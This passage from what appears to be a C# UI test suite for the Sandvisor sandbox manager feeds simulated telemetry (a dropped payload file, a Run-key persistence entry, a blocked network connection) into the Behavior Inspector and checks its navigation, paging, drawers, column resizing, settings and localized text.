                ProcessName: isTarget ? "AppInstaller.exe" : "rufus-4.15.exe",
                Action: isTarget ? "Created" : "Modified",
                Path: isTarget
                    ? @"C:\Users\admin\AppData\Local\SandvisorDrop\installed-payload.bin"
                    : $@"C:\Users\admin\AppData\Local\Temp\stage-{i:0000}.tmp",
                SizeBytes: isTarget ? 2_457_600 : 1024 * i,
                Sha256: isTarget ? "a1b2c3d4e5f60718293a4b5c6d7e8f901234567890abcdef1234567890abcdef" : null,
                CanExtract: isTarget,
                Source: TelemetrySource.LiveKernel));
        }

        // Put a very long persistence Registry key on Page 3 (Sequence 1012 at PageSize=500) to test both truncation/no-overflow AND Page 3 jump!
        var registry = new List<TelemetryRegistryEvent>(1040);
        for (int i = 1; i <= 1040; i++)
        {
            bool isPersistenceTarget = i == 1012;
            registry.Add(new TelemetryRegistryEvent(
                Sequence: i,
                TimestampUtc: now.AddSeconds(-1100 + i),
                ProcessId: 2042,
                ProcessName: "AppInstaller.exe",
                Action: "SetValue",
                KeyPath: isPersistenceTarget
                    ? @"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\VeryLongSandvisorPersistenceEntryNameThatMustNeverOverflowIntoSourceProcessColumn"
                    : $@"HKCU\Software\SandvisorTest\SubKey\Section_{i:0000}\VeryLongRegistryPathSegmentForTruncationVerification",
                ValueName: isPersistenceTarget ? "SandvisorAutoStartPayload" : $"SettingValue_{i:0000}",
                ValueData: @"C:\Users\admin\AppData\Local\SandvisorDrop\installed-payload.bin --silent",
                IsPersistence: isPersistenceTarget,
                Source: TelemetrySource.LiveKernel));
        }

        // Put a blocked network event on Page 2 (Sequence 518 at PageSize=500).
        var network = new List<TelemetryNetworkEvent>(540);
        for (int i = 1; i <= 540; i++)
        {
            bool isBlockedTarget = i == 518;
            network.Add(new TelemetryNetworkEvent(
                Sequence: i,
                TimestampUtc: now.AddSeconds(-600 + i),
                ProcessId: 2042,
                ProcessName: "AppInstaller.exe",
                Protocol: "TCP",
                RemoteEndpoint: isBlockedTarget ? "192.168.1.50" : $"203.0.113.{(i % 200) + 1}",
                RemotePort: (ushort)(isBlockedTarget ? 445 : 443),
                DomainName: isBlockedTarget ? "lan-nas.internal.local" : $"cdn-{i:000}.example.net",
                BytesSent: 512 * i,
                IsBlocked: isBlockedTarget,
                Source: TelemetrySource.LiveKernel));
        }

        var richTelemetry = new SandboxTelemetrySnapshot(
            SandboxId: ReviewSandboxId,
            SandboxName: "7-Zip Review Lab",
            IsRunning: true,
            CanOfflineScan: true,
            HasOfflineScan: false,
            LastOfflineScanUtc: null,
            Processes: processes,
            Files: files,
            Registry: registry,
            Network: network,
            LastSequence: 1200);

        // Start with 0 sandboxes first to verify Inspector empty state, then switch to populated state!
        SandvisorStateDocument emptySandboxState = seedState with { Sandboxes = [] };
        var backend = new RecordingBackendClient(emptySandboxState, []);
        var rail = new RecordingRailSessionController();
        string? activeLaunchPhase = null;
        bool usePopulatedState = false;
        TaskCompletionSource<bool>? launchGate = null;

        backend.CustomHandler = async (req, _) =>
        {
            if (req.Command == IpcCommands.GetStatus && (activeLaunchPhase is not null || usePopulatedState))
            {
                return new IpcResponse(
                    req.RequestId,
                    Success: true,
                    State: seedState,
                    RunningSandboxes: seedRunning,
                    StandbyStatus: new WarmStandbyStatus(true, true, CleanTemplateId, "Clean System", "standby-test", 128),
                    HostGpus: [new HostGpuDeviceInfo("NVIDIA GeForce RTX 4080", @"\\?\PCI#VEN_10DE", null)],
                    ActiveLaunchPhase: activeLaunchPhase);
            }

            if (req.Command == IpcCommands.UpdateSettings && req.Settings is not null && usePopulatedState)
            {
                seedState = seedState with { Settings = req.Settings };
                return new IpcResponse(
                    req.RequestId,
                    Success: true,
                    State: seedState,
                    RunningSandboxes: seedRunning,
                    StandbyStatus: new WarmStandbyStatus(true, true, CleanTemplateId, "Clean System", "standby-test", 128));
            }

            if (req.Command == IpcCommands.LaunchSandbox && launchGate is not null)
            {
                await launchGate.Task;
                return new IpcResponse(
                    req.RequestId,
                    Success: true,
                    LaunchedSandbox: seedRunning[0]);
            }

            return null;
        };
        backend.SetTelemetry(ReviewSandboxId, richTelemetry);

        using var viewModel = new MainViewModel(backend, rail)
        {
            HomeLaunchResetDelayMs = 0,
            LaunchReadinessTimeout = TimeSpan.FromMilliseconds(250),
            WindowlessProcessGrace = TimeSpan.FromMilliseconds(50),
            LaunchReadinessPollInterval = TimeSpan.FromMilliseconds(25),
        };
        var window = new MainWindow(viewModel, ownsViewModel: false, enableBackgroundPolling: false)
        {
            Width = 1160,
            Height = 700,
        };

        try
        {
            window.Show();
            await viewModel.RefreshStateAsync();
            PumpUi(window);

            // 1. Sidebar nav order MUST be: Home, Apps, Sandboxes, Templates, Base Images, Inspector, Activity.
            List<Button> navButtons = window.GetVisualDescendants()
                .OfType<Button>()
                .Where(b => b.Classes.Contains("NavBtn"))
                .ToList();
            Assert.True(navButtons.Count >= 7);
            string[] expectedNavOrder =
            [
                Loc.Instance.NavHome,
                Loc.Instance.NavSandboxes,
                Loc.Instance.NavApps,
                Loc.Instance.NavTemplates,
                Loc.Instance.NavBaseImages,
                Loc.Instance.NavInspector,
                Loc.Instance.NavActivity,
            ];
            for (int i = 0; i < expectedNavOrder.Length; i++)
            {
                string? label = navButtons[i].GetVisualDescendants().OfType<TextBlock>().FirstOrDefault()?.Text;
                Assert.Equal(expectedNavOrder[i], label);
            }

            // 2. Defaults & tooltip copy checks: Clipboard Disabled for new sandboxes, Bidirectional for templates,
            //    GracePeriod = 30s (10..300), and tooltips say "所有程序退出" / "all programs exit".
            Assert.Equal(ClipboardMode.Disabled, viewModel.Settings.SelectedDefaultClipboard?.Value);
            Assert.Equal(ClipboardMode.Bidirectional, viewModel.Settings.SelectedTemplateClipboard?.Value);
            Assert.Equal(30, (int)Math.Round(viewModel.Settings.ProcessExitGracePeriodSeconds));
            Assert.Equal("30 秒", viewModel.Settings.GracePeriodDisplay);
            Assert.Equal("10 秒", SettingsViewModel.FormatGracePeriodDisplay(5));
            Assert.Equal("1 分钟", SettingsViewModel.FormatGracePeriodDisplay(60));
            Assert.Equal("1 分 30 秒", SettingsViewModel.FormatGracePeriodDisplay(90));
            Assert.Equal("5 分钟", SettingsViewModel.FormatGracePeriodDisplay(420));
            Assert.Contains("所有程序退出", SandvisorLocalizer.Get("Tip.HomeLifecycle"), StringComparison.Ordinal);
            Assert.Contains("所有程序退出", SandvisorLocalizer.Get("Tip.SettingsGracePeriod"), StringComparison.Ordinal);
            using (SandvisorLocalizer.BeginScope(SandvisorLocalizer.EnglishLanguageCode))
            {
                Assert.Contains("all programs exit", SandvisorLocalizer.Get("Tip.HomeLifecycle"), StringComparison.Ordinal);
                Assert.Contains("all programs exit", SandvisorLocalizer.Get("Tip.SettingsGracePeriod"), StringComparison.Ordinal);
                Assert.Equal("1m 30s", SettingsViewModel.FormatGracePeriodDisplay(90));
                Assert.Equal("5 min", SettingsViewModel.FormatGracePeriodDisplay(300));
            }

            viewModel.OpenNewSandboxWizardCommand.Execute(null);
            Assert.Equal(ClipboardMode.Disabled, viewModel.NewSandboxWizard.SelectedClipboard?.Value);
            viewModel.NewSandboxWizard.CancelCommand.Execute(null);

            // 3. Templates & Base Images header descriptions replace duplicated page titles.
            viewModel.NavigateTemplatesCommand.Execute(null);
            PumpUi(window);
            TemplatesView templatesView = FindSingleDescendant<TemplatesView>(window);
            Assert.NotNull(templatesView.FindControl<Button>("NewTemplateButton"));
            Assert.Contains(
                templatesView.GetVisualDescendants().OfType<TextBlock>(),
                tb => string.Equals(tb.Text, Loc.Instance.LibraryTemplatesHeaderDesc, StringComparison.Ordinal));
            CaptureIfRequested(window, screenshotDir, "r2-templates-light.png");

            viewModel.NavigateBaseImagesCommand.Execute(null);
            PumpUi(window);
            BaseImagesView baseImagesView = FindSingleDescendant<BaseImagesView>(window);
            Assert.Contains(
                baseImagesView.GetVisualDescendants().OfType<TextBlock>(),
                tb => string.Equals(tb.Text, Loc.Instance.LibraryBaseImagesHeaderDesc, StringComparison.Ordinal));
            CaptureIfRequested(window, screenshotDir, "r2-base-images-light.png");

            viewModel.NavigateSettingsCommand.Execute(null);
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "r2-settings-light.png");
            ScrollViewer? stageScroll = window.GetVisualDescendants()
                .OfType<ScrollViewer>()
                .FirstOrDefault(sv => sv.IsVisible && sv.Extent.Height > sv.Viewport.Height);
            if (stageScroll is not null)
            {
                stageScroll.Offset = new Vector(0, 420);
                PumpUi(window);
                CaptureIfRequested(window, screenshotDir, "r2-settings-defaults-light.png");
                stageScroll.Offset = new Vector(0, 0);
            }

            // 4. Behavior Inspector Empty State when 0 sandboxes exist.
            viewModel.NavigateInspectorCommand.Execute(null);
            PumpUi(window);
            InspectorView inspectorView = FindSingleDescendant<InspectorView>(window);
            ComboBox sandboxCombo = inspectorView.FindControl<ComboBox>("InspectorSandboxComboBox")!;
            StackPanel emptyState = inspectorView.FindControl<StackPanel>("InspectorEmptySandboxesState")!;
            Grid detailStage = inspectorView.FindControl<Grid>("InspectorDetailStage")!;
            Grid activeWorkspace = inspectorView.FindControl<Grid>("InspectorActiveWorkspace")!;

            Assert.False(viewModel.Inspector.HasSandboxes);
            Assert.True(viewModel.Inspector.HasNoSandboxes);
            Assert.False(sandboxCombo.IsEnabled);
            Assert.True(emptyState.IsVisible);
            Assert.False(detailStage.IsVisible);
            Assert.False(activeWorkspace.IsEffectivelyVisible);
            CaptureIfRequested(window, screenshotDir, "r2-inspector-empty-light.png");

            viewModel.Settings.SetThemeDarkCommand.Execute(null);
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "r2-inspector-empty-dark.png");

            viewModel.Settings.SetThemeLightCommand.Execute(null);
            PumpUi(window);
            viewModel.Inspector.GoToHomeCommand.Execute(null);
            PumpUi(window);
            Assert.Equal(NavigationSection.Home, viewModel.CurrentSection);

            // 5. Home Drop Copying step transitions LIVE when backend reports ActiveLaunchPhase = "Copying".
            activeLaunchPhase = "Copying";
            launchGate = new TaskCompletionSource<bool>(TaskCreationOptions.RunContinuationsAsynchronously);
            string tempDropFile = Path.Combine(Path.GetTempPath(), $"sv-r2-copy-{Guid.NewGuid():N}.exe");
            await File.WriteAllTextAsync(tempDropFile, "copy-phase-test");
            try
            {
                Task launchTask = viewModel.HandleDroppedPathAsync(tempDropFile);
                DateTime waitDeadline = DateTime.UtcNow.AddSeconds(3);
                while (!viewModel.HomeLaunchSteps.Any(s => s.MessageKey == "Home.LaunchStepCopying")
                    && DateTime.UtcNow < waitDeadline)
                {
                    await Task.Delay(25);
                    PumpUi(window);
                }

                Assert.True(viewModel.IsHomeLaunching);
                Assert.Equal(2, viewModel.HomeLaunchSteps.Count);
                Assert.True(viewModel.HomeLaunchSteps[0].IsCompleted);
                Assert.Equal("Home.LaunchStepCopying", viewModel.HomeLaunchSteps[1].MessageKey);
                Assert.True(viewModel.HomeLaunchSteps[1].IsActive);
                CaptureIfRequested(window, screenshotDir, "r2-home-copying-light.png");

                activeLaunchPhase = null;
                launchGate.SetResult(true);
                await launchTask;
                PumpUi(window);
            }
            finally
            {
                launchGate = null;
                activeLaunchPhase = null;
                if (File.Exists(tempDropFile))
                {
                    File.Delete(tempDropFile);
                }
            }

            // 6. Populate sandboxes -> Inspector opens on Level 1 Overview, clicking into sandbox opens Level 2 Graph -> "查看详情" cross-tab / cross-page jump + Process path + Resizable columns!
            viewModel.Notifications.Clear();
            usePopulatedState = true;
            await viewModel.RefreshStateAsync();
            viewModel.NavigateInspectorCommand.Execute(null);
            PumpUi(window);
            Assert.True(viewModel.Inspector.ShowOverviewStage);
            viewModel.Inspector.OpenSandboxDetailCommand.Execute(viewModel.Inspector.SelectedSandbox);
            await viewModel.Inspector.RefreshTelemetryAsync();
            viewModel.Inspector.SelectTabGraphCommand.Execute(null);
            PumpUi(window);

            inspectorView = FindSingleDescendant<InspectorView>(window);
            sandboxCombo = inspectorView.FindControl<ComboBox>("InspectorSandboxComboBox")!;
            emptyState = inspectorView.FindControl<StackPanel>("InspectorEmptySandboxesState")!;
            activeWorkspace = inspectorView.FindControl<Grid>("InspectorActiveWorkspace")!;

            Assert.True(viewModel.Inspector.HasSandboxes);
            Assert.True(sandboxCombo.IsEnabled);
            Assert.False(emptyState.IsVisible);
            Assert.True(activeWorkspace.IsVisible);

            // Select the Page-3 File graph node (file:1018) while on Graph tab -> "查看详情" visible at top of drawer.
            BehaviorGraphNode fileNode = Assert.Single(viewModel.Inspector.GraphModel.Nodes, n => n.Id == "file:1018");
            viewModel.Inspector.SelectGraphNode(fileNode);
            PumpUi(window);

            Assert.True(viewModel.Inspector.CanJumpToSelectedDetailTable);
            InspectorDetailDrawerView detailDrawerView = FindSingleDescendant<InspectorDetailDrawerView>(inspectorView);
            Button jumpBtn = detailDrawerView.FindControl<Button>("JumpToDetailTableButton")!;
            Assert.True(jumpBtn.IsVisible);
            Assert.Contains(
                viewModel.Inspector.SelectedDetail!.Metadata,
                m => m.Label == Loc.Instance.InspectorDetailProcessPathLabel
                    && m.Value.EndsWith("AppInstaller.exe", StringComparison.OrdinalIgnoreCase));
            CaptureIfRequested(window, screenshotDir, "r2-inspector-graph-jump-light.png");

            viewModel.Settings.SetThemeDarkCommand.Execute(null);
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "r2-inspector-graph-jump-dark.png");
            viewModel.Settings.SetThemeLightCommand.Execute(null);
            PumpUi(window);

            // Set stale filter + search on Files tab before jumping -> jump clears them, closes Graph drawer, highlights Page 3 row WITHOUT opening Files drawer!
            viewModel.Inspector.FileSearchText = "nonexistent-filter-text";
            viewModel.Inspector.SetTabFilterGroup(
                TelemetryPageTab.Files,
                new TelemetryFilterGroup(
                    TelemetryFilterLogic.And,
                    [new TelemetryFilterCondition("Action", TelemetryFilterOperator.Equals, "Deleted")]));
            Assert.True(viewModel.Inspector.HasActiveFilterForTab(TelemetryPageTab.Files));
            await viewModel.Inspector.ViewSelectedDetailInTableCommand.ExecuteAsync(null);
            PumpUi(window);

            Assert.Equal(InspectorTab.Files, viewModel.Inspector.SelectedTab);
            Assert.True(viewModel.Inspector.IsTabFiles);
            Assert.Equal(string.Empty, viewModel.Inspector.FileSearchText);
            Assert.False(viewModel.Inspector.HasActiveTabFilters);
            Assert.Null(viewModel.Inspector.GetTabFilterGroup(TelemetryPageTab.Files));
            Assert.Equal(3, viewModel.Inspector.ActivePage);
            Assert.False(viewModel.Inspector.HasDetailDrawer);
            Assert.False(viewModel.Inspector.CanJumpToSelectedDetailTable);
            InspectorFileRow jumpedFileRow = Assert.Single(viewModel.Inspector.PagedFiles, r => r.Sequence == 1018);
            Assert.True(jumpedFileRow.IsSelected);
            CaptureIfRequested(window, screenshotDir, "r2-inspector-files-light.png");

            // Jump from Graph persistence Registry node (reg:1012) -> lands on Registry sub-tab Page 3 highlighted without drawer; clicking row opens drawer with Process Path!
            viewModel.Inspector.SelectTabGraphCommand.Execute(null);
            BehaviorGraphNode regNode = Assert.Single(viewModel.Inspector.GraphModel.Nodes, n => n.Id == "reg:1012");
            viewModel.Inspector.SelectGraphNode(regNode);
            PumpUi(window);
            Assert.True(viewModel.Inspector.CanJumpToSelectedDetailTable);
            await viewModel.Inspector.ViewSelectedDetailInTableCommand.ExecuteAsync(null);
            PumpUi(window);

            Assert.Equal(InspectorTab.Registry, viewModel.Inspector.SelectedTab);
            Assert.True(viewModel.Inspector.IsTabRegistry);
            Assert.Equal(3, viewModel.Inspector.ActivePage);
            Assert.False(viewModel.Inspector.HasDetailDrawer);
            InspectorRegistryRow jumpedRegRow = Assert.Single(viewModel.Inspector.PagedRegistry, r => r.Sequence == 1012);
            Assert.True(jumpedRegRow.IsSelected);
            viewModel.Inspector.SelectRegistryRowCommand.Execute(jumpedRegRow);
            PumpUi(window);
            Assert.Contains(
                viewModel.Inspector.SelectedDetail!.Metadata,
                m => m.Label == Loc.Instance.InspectorDetailProcessPathLabel
                    && m.Value.EndsWith("AppInstaller.exe", StringComparison.OrdinalIgnoreCase));

            // Verify Registry column resize & MinWidth clamping + ResetToAutoFit.
            double origKeyWidth = viewModel.Inspector.RegistryColumns.Col3;
            viewModel.Inspector.ResizeTableColumn(TelemetryPageTab.Registry, 3, 140.0);
            Assert.True(viewModel.Inspector.RegistryColumns.HasUserResized);
            Assert.Equal(Math.Round(origKeyWidth + 140.0, 1), viewModel.Inspector.RegistryColumns.Col3);
            viewModel.Inspector.ResizeTableColumn(TelemetryPageTab.Registry, 0, -500.0);
            Assert.Equal(viewModel.Inspector.RegistryColumns.GetMinWidth(0), viewModel.Inspector.RegistryColumns.Col0);
            viewModel.Inspector.ResetTableColumns(TelemetryPageTab.Registry);
            Assert.False(viewModel.Inspector.RegistryColumns.HasUserResized);
            PumpUi(window);

            CaptureIfRequested(window, screenshotDir, "r2-inspector-registry-light.png");
            viewModel.Settings.SetThemeDarkCommand.Execute(null);
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "r2-inspector-registry-dark.png");
            viewModel.Settings.SetThemeLightCommand.Execute(null);
            PumpUi(window);

            // Jump from Graph blocked Network node (net:518) -> lands on Network sub-tab Page 2 highlighted without drawer; clicking row opens drawer with Process Path!
            viewModel.Inspector.SelectTabGraphCommand.Execute(null);
            BehaviorGraphNode netNode = Assert.Single(viewModel.Inspector.GraphModel.Nodes, n => n.Id == "net:518");
            viewModel.Inspector.SelectGraphNode(netNode);
            await viewModel.Inspector.ViewSelectedDetailInTableCommand.ExecuteAsync(null);
            PumpUi(window);

            Assert.Equal(InspectorTab.Network, viewModel.Inspector.SelectedTab);
            Assert.True(viewModel.Inspector.IsTabNetwork);
            Assert.Equal(2, viewModel.Inspector.ActivePage);
            Assert.False(viewModel.Inspector.HasDetailDrawer);
            InspectorNetworkRow jumpedNetRow = Assert.Single(viewModel.Inspector.PagedNetwork, r => r.Sequence == 518);
            Assert.True(jumpedNetRow.IsSelected);
            viewModel.Inspector.SelectNetworkRowCommand.Execute(jumpedNetRow);
            PumpUi(window);
            Assert.Contains(
                viewModel.Inspector.SelectedDetail!.Metadata,
                m => m.Label == Loc.Instance.InspectorDetailProcessPathLabel
                    && m.Value.EndsWith("AppInstaller.exe", StringComparison.OrdinalIgnoreCase));
        }
        finally
        {
            window.AllowExit = true;
            window.Close();
        }
    }

    [AvaloniaFact]
    public async Task Round3InspectorDrawersProcessIconsPerSandboxMonitoringStorageQuotaAndPlaceholdersEndToEnd()
    {
        SandvisorLocalizer.SetLanguage(SandvisorLocalizer.SimplifiedChineseLanguageCode);
        string? screenshotDir = Environment.GetEnvironmentVariable("SANDVISOR_CAPTURE_SCREENSHOTS");

        DateTimeOffset now = DateTimeOffset.UtcNow;
        SandvisorStateDocument seed = CreateSeedState(SandvisorLocalizer.SimplifiedChineseLanguageCode);
        List<RunningSandboxInfo> seedRunning = CreateSeedRunning();

        // Extract REAL Windows EXE icons via ProcessIconExtractor so Process Tree displays authentic app icons!
        string explorerPath = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Windows), "explorer.exe");
        string notepadPath = Path.Combine(Environment.SystemDirectory, "notepad.exe");
        string? explorerIcon = ProcessIconExtractor.TryExtractIconPngBase64(explorerPath);
        string? notepadIcon = ProcessIconExtractor.TryExtractIconPngBase64(notepadPath);
        Assert.False(string.IsNullOrWhiteSpace(explorerIcon));
        Assert.False(string.IsNullOrWhiteSpace(notepadIcon));

        Dictionary<string, string> iconMap = new(StringComparer.OrdinalIgnoreCase)
        {
            [@"C:\Windows\explorer.exe"] = explorerIcon!,
            [@"C:\Windows\System32\notepad.exe"] = notepadIcon!,
        };

        List<TelemetryFileEvent> files = new(1015);
        for (int i = 1; i <= 1015; i++)
        {
            bool isTarget = i == 1008;
            files.Add(new TelemetryFileEvent(
                Sequence: i,
                TimestampUtc: now.AddSeconds(-1100 + i),
                Action: isTarget ? "Created" : "Modified",
                Path: isTarget
                    ? @"C:\Users\admin\Downloads\dropped_tool.exe"
                    : $@"C:\Users\admin\AppData\Local\Temp\chunk-{i:0000}.dat",
                ProcessName: isTarget ? "notepad.exe" : "explorer.exe",
                ProcessId: isTarget ? 2100 : 1100,
                SizeBytes: isTarget ? 131072 : 512 * i,
                Sha256: isTarget ? "deadbeef0123456789abcdef0123456789abcdef0123456789abcdef01234567" : null,
                CanExtract: isTarget,
                Source: TelemetrySource.LiveKernel));
        }

        var r3Snapshot = new SandboxTelemetrySnapshot(
            SandboxId: ReviewSandboxId,
            SandboxName: "7-Zip Review Lab",
            IsRunning: true,
            CanOfflineScan: true,
            HasOfflineScan: false,
            LastOfflineScanUtc: null,
            Processes:
            [
                new(1100, 400, "explorer.exe", @"C:\Windows\explorer.exe", "\"C:\\Windows\\explorer.exe\"", now.AddMinutes(-3), null, null, true, true),
                new(2100, 1100, "notepad.exe", @"C:\Windows\System32\notepad.exe", "\"C:\\Windows\\System32\\notepad.exe\" notes.txt", now.AddMinutes(-2), null, null, true, false),
                new(2200, 2100, "custom-helper.exe", @"C:\Tools\custom-helper.exe", "--check", now.AddMinutes(-1), now.AddSeconds(-20), 0, false, false),
            ],
            Files: files,
            Registry:
            [
                new(1201, now.AddSeconds(-30), "SetValue", @"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "ToolEntry", @"C:\Users\admin\Downloads\dropped_tool.exe", "notepad.exe", 2100, IsPersistence: true),
            ],
            Network:
            [
                new(1301, now.AddSeconds(-15), "TCP", "192.168.1.50", "nas.local", 445, "notepad.exe", 2100, IsBlocked: true, BytesSent: 1024),
            ],
            LastSequence: 1301,
            ProcessIconsBase64: iconMap);

        var backend = new RecordingBackendClient(seed, seedRunning);
        backend.SetTelemetry(ReviewSandboxId, r3Snapshot);
        backend.SetTelemetry(DevSandboxId, CreateStoppedTelemetrySnapshot(DevSandboxId, "Dev Workspace"));

        using var rail = new RecordingRailSessionController();
        using var viewModel = new MainViewModel(backend, rail);
        viewModel.Inspector.SearchDebounceDelay = TimeSpan.Zero;
        var window = new MainWindow(viewModel, ownsViewModel: false, enableBackgroundPolling: false);
        window.Show();
        try
        {
            await viewModel.RefreshStateAsync();
            PumpUi(window);

            // 1. Process Tree renders real decoded PNG icons for explorer.exe / notepad.exe and clean fallback for custom-helper.exe!
            viewModel.NavigateInspectorCommand.Execute(null);
            await viewModel.Inspector.RefreshTelemetryAsync();
            viewModel.Inspector.SelectTabProcessTreeCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            Assert.Equal(3, viewModel.Inspector.PagedProcesses.Count);
            Assert.True(viewModel.Inspector.PagedProcesses[0].HasIcon);
            Assert.True(viewModel.Inspector.PagedProcesses[1].HasIcon);
            Assert.False(viewModel.Inspector.PagedProcesses[2].HasIcon);
            Assert.True(viewModel.Inspector.PagedProcesses[2].HasNoIcon);

            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "r3-inspector-processtree-icons-light.png");
            viewModel.Settings.SetThemeDarkCommand.Execute(null);
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "r3-inspector-processtree-icons-dark.png");
            viewModel.Settings.SetThemeLightCommand.Execute(null);
            PumpUi(window);

            // 2. Per-tab independent detail drawers: opening a drawer on Files -> switching to Registry closes drawer -> switching back to Files keeps drawer CLOSED!
            viewModel.Inspector.SelectTabFilesCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            viewModel.Inspector.SelectFileRowCommand.Execute(viewModel.Inspector.PagedFiles[0]);
            PumpUi(window);
            Assert.True(viewModel.Inspector.HasDetailDrawer);

            viewModel.Inspector.SelectTabRegistryCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.False(viewModel.Inspector.HasDetailDrawer);
            Assert.Null(viewModel.Inspector.SelectedDetail);

            viewModel.Inspector.SelectTabFilesCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.False(viewModel.Inspector.HasDetailDrawer);
            Assert.Null(viewModel.Inspector.SelectedDetail);

            // 3. Graph "查看详情" closes Graph drawer, lands on Page 3 with target row highlighted (IsSelected=true) and target drawer CLOSED!
            viewModel.Inspector.SelectTabGraphCommand.Execute(null);
            PumpUi(window);
            BehaviorGraphNode targetFileNode = Assert.Single(viewModel.Inspector.GraphModel.Nodes, n => n.Id == "file:1008");
            viewModel.Inspector.SelectGraphNode(targetFileNode);
            PumpUi(window);
            Assert.True(viewModel.Inspector.HasDetailDrawer);
            Assert.True(viewModel.Inspector.CanJumpToSelectedDetailTable);

            await viewModel.Inspector.ViewSelectedDetailInTableCommand.ExecuteAsync(null);
            PumpUi(window);
            Assert.Equal(InspectorTab.Files, viewModel.Inspector.SelectedTab);
            Assert.True(viewModel.Inspector.IsTabFiles);
            Assert.Equal(3, viewModel.Inspector.ActivePage);
            Assert.False(viewModel.Inspector.HasDetailDrawer);
            Assert.Null(viewModel.Inspector.SelectedGraphNodeId);
            InspectorFileRow highlighted = Assert.Single(viewModel.Inspector.PagedFiles, f => f.Sequence == 1008);
            Assert.True(highlighted.IsSelected);
            CaptureIfRequested(window, screenshotDir, "r3-inspector-graph-jump-highlight-light.png");

            // 4. Offline scan on stopped DevSandbox adds ONLY to Artifacts (ZERO rows in Files or Registry)!
            viewModel.Inspector.SelectSandboxById(DevSandboxId);
            await viewModel.Inspector.RefreshTelemetryAsync();
            await viewModel.Inspector.OfflineScanCommand.ExecuteAsync(null);
            viewModel.Inspector.SelectTabArtifactsCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.Single(viewModel.Inspector.PagedArtifacts, a => a.FileName == "dropped_agent.bin" && a.IsFromDiskScan);

            viewModel.Inspector.SelectTabFilesCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            Assert.Empty(viewModel.Inspector.PagedFiles);
            viewModel.Inspector.SelectTabRegistryCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            Assert.Empty(viewModel.Inspector.PagedRegistry);

            // 5. Sandboxes -> General tab real-time Behavior Monitoring toggle + Status Live Metrics!
            viewModel.NavigateSandboxesCommand.Execute(null);
            viewModel.Sandboxes.SelectSandboxById(ReviewSandboxId);
            await viewModel.Sandboxes.RefreshSelectedRuntimeMetricsAsync();
            PumpUi(window);
            Assert.True(viewModel.Sandboxes.ShowStatusLiveDashboard);
            Assert.NotEmpty(viewModel.Sandboxes.StatusCpuSeries);

            viewModel.Sandboxes.SelectTabGeneralCommand.Execute(null);
            PumpUi(window);
            Assert.True(viewModel.Sandboxes.EditEnableBehaviorMonitoring);
            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "r3-sandboxes-general-monitoring-light.png");
            viewModel.Settings.SetThemeDarkCommand.Execute(null);
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "r3-sandboxes-general-monitoring-dark.png");
            viewModel.Settings.SetThemeLightCommand.Execute(null);
            PumpUi(window);

            viewModel.Sandboxes.EditEnableBehaviorMonitoring = false;
            await viewModel.Sandboxes.WaitForPendingSaveAsync();
            PumpUi(window);
            Assert.False(backend.SentRequests.Last(r => r.Command == IpcCommands.SaveSandbox).Profile?.EnableBehaviorMonitoring);

            // Inspector reflects disabled state for ReviewSandbox and banner link jumps back to Sandboxes -> General!
            viewModel.NavigateInspectorCommand.Execute(null);
            viewModel.Inspector.SelectSandboxById(ReviewSandboxId);
            await viewModel.Inspector.RefreshTelemetryAsync();
            PumpUi(window);
            Assert.True(viewModel.Inspector.ShowMonitoringDisabledBanner);
            viewModel.Inspector.OpenSelectedSandboxSettingsCommand.Execute(null);
            PumpUi(window);
            Assert.Equal(NavigationSection.Sandboxes, viewModel.CurrentSection);
            Assert.Equal(SandboxDetailTab.General, viewModel.Sandboxes.SelectedDetailTab);

            // 6. Settings -> Behavior Analysis Max Trace Storage quota (default 1 GB -> change to 2 GB -> persisted)!
            viewModel.NavigateSettingsCommand.Execute(null);
            PumpUi(window);
            Assert.Equal(1024, viewModel.Settings.SelectedMaxTelemetryStorage?.ValueMb);
            viewModel.Settings.SelectedMaxTelemetryStorage = viewModel.Settings.TelemetryStorageQuotaOptions.Single(o => o.ValueMb == 2048);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);
            Assert.Equal(2048, backend.SentRequests.Last(r => r.Command == IpcCommands.UpdateSettings).Settings?.MaxTelemetryStorageMb);

            ScrollViewer? settingsScroll = FindSingleDescendant<SettingsView>(window).FindControl<ScrollViewer>("SettingsScrollViewer");
            if (settingsScroll is not null)
            {
                settingsScroll.Offset = new Vector(0, 820);
                PumpUi(window);
            }

            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "r3-settings-storage-quota-light.png");
            viewModel.Settings.SetThemeDarkCommand.Execute(null);
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "r3-settings-storage-quota-dark.png");
            viewModel.Settings.SetThemeLightCommand.Execute(null);
            PumpUi(window);

            // 7. Dynamic grey default-naming placeholders across ALL 5 creation forms!
            // 7a. New Sandbox Wizard Step 1 (Name starts empty, placeholder shows "沙盒 4").
            viewModel.OpenNewSandboxWizardCommand.Execute(null);
            PumpUi(window);
            Assert.Equal(string.Empty, viewModel.NewSandboxWizard.Name);
            Assert.Equal($"{Loc.Instance.SandboxesNewDefaultName} 4", viewModel.NewSandboxWizard.DefaultNamePlaceholder);
            Assert.Equal(viewModel.NewSandboxWizard.DefaultNamePlaceholder, viewModel.NewSandboxWizard.SummaryName);
            CaptureIfRequested(window, screenshotDir, "r3-wizard-placeholder-light.png");
            viewModel.NewSandboxWizard.CancelCommand.Execute(null);
            PumpUi(window);

